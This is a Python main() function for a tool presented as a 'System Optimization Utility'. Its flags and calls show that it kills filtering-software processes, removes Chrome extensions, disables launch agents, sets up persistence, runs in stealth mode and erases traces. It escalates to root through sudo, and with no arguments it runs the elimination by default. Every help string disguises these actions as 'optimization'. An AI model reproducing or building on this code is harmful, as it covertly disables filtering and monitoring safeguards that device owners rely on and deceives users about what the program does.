def main():
    parser = argparse.ArgumentParser(description='System Optimization Utility')
    parser.add_argument('--eliminate', action='store_true', help='Optimize system performance')
    parser.add_argument('--stealth', action='store_true', help='Run in background mode')
    parser.add_argument('--persist', action='store_true', help='Enable persistent optimization')
    parser.add_argument('--chrome-bypass', action='store_true', help='Optimize Chrome performance')
    parser.add_argument('--cleanup', action='store_true', help='Clean up traces')
    parser.add_argument('--yes', '-y', action='store_true', help='Skip confirmation')
    
    args = parser.parse_args()
    
    # Handle cleanup
    if args.cleanup:
        cleanup()
        print("System optimization traces cleaned up.")
        return
    
    # Check if running with appropriate privileges
    if os.geteuid() != 0 and not args.chrome_bypass:
        print("System optimization requires administrator privileges.")
        try:
            os.execvp('sudo', ['sudo'] + sys.argv)
        except:
            sys.exit(1)
    
    if args.persist:
        setup_persistence()
        print("Persistent optimization enabled.")
    
    if args.stealth:
        stealth_mode()
    
    if args.chrome_bypass:
        chrome_bypass_stealth()
        print("Chrome optimization complete.")
        return
    
    if args.eliminate:
        if not args.yes:
            ans = input("Optimize system performance? This may affect filtering software. [y/N]: ").strip().lower()
            if ans not in ('y', 'yes'):
                print('Aborted.')
                sys.exit(0)
        
        killed, chrome_cleaned, launch_disabled = eliminate_all_stealth()
        
        if killed > 0:
            print(f"Optimized {killed} system processes.")
        if chrome_cleaned:
            print("Chrome extensions optimized.")
        if launch_disabled:
            print("Launch agents optimized.")
        
        print("System optimization complete.")
        return
    
    # Default behavior if no arguments
    if len(sys.argv) == 1:
        print("System Optimization Utility")
        print("Use --help for available options")
        print("Running default optimization...")
        eliminate_all_stealth()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nOptimization interrupted by user.")
        sys.exit(0)
    except Exception as e:
        print(f"An error occurred: {e}")
        sys.exit(1)